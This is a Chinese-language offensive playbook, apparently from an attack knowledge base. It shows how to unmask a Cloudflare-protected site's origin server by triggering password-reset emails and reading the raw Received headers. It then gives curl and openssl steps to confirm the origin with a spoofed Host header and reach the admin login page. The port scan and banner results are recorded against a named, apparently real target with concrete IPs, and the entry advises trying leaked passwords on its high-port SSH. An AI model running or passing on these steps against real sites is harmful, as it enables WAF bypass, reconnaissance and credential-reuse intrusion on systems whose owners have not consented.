# 找回密码邮件头泄露 Cloudflare 源站 IP

## 适用面
- 站点在 Cloudflare 后面，但**邮件是自己发**的（自建 Postfix/Exim，或应用直连 25/587 投递）。
- 任意需发验证邮件的入口：找回密码 / 注册验证 / 邮箱绑定 / 提现通知。**未认证即可触发**是常态。
- 成果：拿到真实源站 IP，绕过 CF 的 WAF/限速/封禁做应用层验证；同时暴露 SSH/MySQL/WS 等旁路。

与「TLS 证书 CN 反查子域」那条同理但通道不同：那条靠 DNS/子域，这条靠**邮件链**，适用于子域全挂 CF、证书也只出现在 CF 边缘的场景。

---

## 前置条件
1. 目标域一个能触发发信的身份：已注册邮箱最好；未注册邮箱在 `reset` 模式下通常也会返回 200 并发信（存在性不回显）。
2. 一个能读到**原始报文（raw source，不是正文）**的临时信箱。mail.tm 可用：
   - `POST https://api.mail.tm/accounts` `{"address":"<x>@<可用域>","password":"<p>"}`
   - `POST https://api.mail.tm/token` 同凭据 → `id_token`（JWT）
3. 出口能直连任意 IP:443 / 高端口（本机代理必须显式绕过，见 §6）。

---

## §1 未认证触发验证邮件

```bash
curl -sS -X POST 'https://<DOMAIN>/api/auth/code' \
  -H 'Content-Type: application/json' \
  -d '{"mode":"email","target":"<临时邮箱>","country_code":1,"purpose":"reset"}'
```

期望：`HTTP 200 {"status":"success","code":200,"data":{"expires_in":600}}`。
不回显「邮箱是否存在」，所以**用不在库里的地址也能触发**，先跑这一步再建信箱也行。

## §2 取原始报文 —— 关键判据在这里

```bash
# 列信
curl -sS 'https://api.mail.tm/messages' -H "Authorization: Bearer $JWT"
# 取原始源码（不是 html/text 字段）
curl -sS "https://api.mail.tm/sources/<MESSAGE_ID>" -H "Authorization: Bearer $JWT"
```

返回 JSON 的 `data` 字段就是完整 .eml。**从下往上读 Received**（最下面是最早的一跳，最上面是最终投递）：

```
Received: from hognose1.porkbun.com (hognose1.porkbun.com [35.82.102.206])   <- 第3跳：发信服务商出口
        by in.mail.tm (Haraka/3.1.7) ...
Received: from S202604036821.localdomain (unknown [154.204.30.50])            <- 第2跳：自建中继
        (Authenticated sender: support@<DOMAIN>)
        by hognose1.porkbun.com (Postfix) with ESMTPSA
Received: from bodegv.com (unknown [207.56.10.8])                            <- 第1跳：应用/源站 ★
        by S202604036821.localdomain (Postfix) with ESMTP id ...
```

判据：
- **方括号里的 IP 是 Postfix 记录的 TCP 对端地址，不可由发件人伪造成任意值**——这是它比 `X-Originating-IP` / `X-Forwarded-For` 之类头部可靠的原因。
- 注意 `(unknown [...])` 只说明对端没设 PTR，**不代表 IP 不可信**。
- 一跳是公网邮件服务商、一跳是 `.localdomain`/随机主机名、一跳是品牌域——中间这跳就是运营方自建中继，它的上游 IP 就是源站。
- ⚠️ 只有**第一个受信 MTA 之下**的 Received 才可信。若最上面几跳看起来像发件人自己塞的（缺 `by` 的主机名、时间乱序），从第一个真实的 `by <已知 MTA>` 往下读。

记下两个 IP：源站 `<ORIGIN_IP>`、中继 `<RELAY_IP>`。中继也常是同一台/同一机房，一起收。

## §3 源站定性（证书 SAN）

```bash
openssl s_client -connect <ORIGIN_IP>:443 -servername <DOMAIN> -showcerts </dev/null 2>/dev/null \
 | openssl x509 -noout -subject -ext subjectAltName
```

期望：subject 是运营方某个品牌域，SAN 列出**该运营方全部同批品牌域名**（一次 10+ 个）。
同 IP 持有多品牌证书 ⇒ 这不是碰巧共用的托管机，而是运营方自己的源站。同时这份 SAN 就是后面 Host 头的候选清单。

## §4 直连复核（业务一致性，唯一有效的确认）

```bash
# 走 CF 的正常响应，先存基线
curl -sS 'https://<DOMAIN>/api/index' -o cf.json

# 绕过代理直连源站
curl -k -sS --noproxy '*' -H 'Host: <DOMAIN>' "https://<ORIGIN_IP>/api/index" -o origin.json
python3 - <<'EOF'
import json
a=json.load(open('cf.json')); b=json.load(open('origin.json'))
print('keys equal:', set(a['data'])==set(b['data']))
print('time diff :', abs(a.get('time',0)-b.get('time',0)))
EOF
```

判据（三条同时成立）：
1. `data` 下**每个键都相同**（含业务字段、第三方服务地址、appId 等）；
2. 顶层 `time` 只差 0–2 秒 ⇒ 同一实时应用，不是静态缓存；
3. 后台入口同样可达：`curl -k -sS --noproxy '*' -H 'Host: <DOMAIN>' https://<ORIGIN_IP>/adminlink/auth/login` 返回**真实登录页**而非 CF 的挑战页。

只看到 200 不够——nginx 默认站、CDN 缓存、WAF 拦截页都会给 200。

## §5 服务面枚举（旁路入口）

```bash
naabu -host <ORIGIN_IP> -p - -silent
nc -nv <ORIGIN_IP> <ssh_port>          # 期望 SSH-2.0-OpenSSH_...
```

本目标实测开放：
```
80, 443, 3306, 888,
15001, 16001, 17001, 18001, 25001, 26001,   # workerman/WebSocket 连续端口段
22422, 39988                                # 高端口 SSH
39988 -> SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.18
3306  -> ERROR 1130 Host '<我们的出口IP>' is not allowed to connect
```

- 3306 回 `ERROR 1130` 是**端口真开 + 按 IP 白名单拒绝**，不是假开。判法要至少两个不同出口各打一次 + 同机 443 取阳性对照（详见 KB `mysql-3306-exposed-host-not-allowed-ip-whitelist-three-egres`）。
- 连续 1xxxx 端口段 = PHP workerman，通常就是站内 WebSocket/推送，可当作绕过 CF 的实时信道入口。
- 高端口 SSH 是口令复用/横向的首选目标：拿站内任何一处泄露的账密先试 39988/22422，而不是 22。

## §6 避坑

1. **必须 `--noproxy '*'`**。本地 HTTP 代理会按 Host 分流，把任意 IP 都回成 200 登录页，制造"源站命中"的假象（KB `proxy-host-header-false-origin`）。所有复核命令都要加。
2. Host 头候选不是只有主域：直接用 §3 证书 SAN 里的全部域名逐个试，源站 vhost 常只配了其中几个。
3. 源站 443 直连超时/被重置很常见（入站只放行 CF 段）。此时**别在 443 上死磕**：先试 80/888，再确认 SSH/MySQL 入口可用，把成果转成"旁路验证 + 口令复用"方向。
4. 邮箱侧只看正文没用，一定要 `raw source`；很多前端只展示正文，Received 链要原始报文才有。

## §7 失败时的常见原因
| 现象 | 原因 | 处置 |
|---|---|---|
| Received 里只有 SES/SendGrid/大厂 SMTP 的公网 IP | 邮件外包，链中无运营方主机 | 换 `purpose=register`/`bind`，或换同运营方其他品牌域触发；查 DKIM `d=` 找自建域 |
| 源站 443 全超时 | 源站防火墙只放行 CF 段 | 换 80/888；改从云主机出口试；转 SSH/MySQL 方向 |
| 直连 200 但内容不对 | 没带对 Host / 带错 SNI | 用 SAN 全表遍历 Host，且固定 `-servername` |
| `data` 键对不上 | 命中了中继机或默认站 | 换 IP 再验；中继 154.x 那台通常也开 80/443 但不是业务 |
| 结论时好时坏 | 走了本地代理 | 全部命令补 `--noproxy '*'` 复跑 |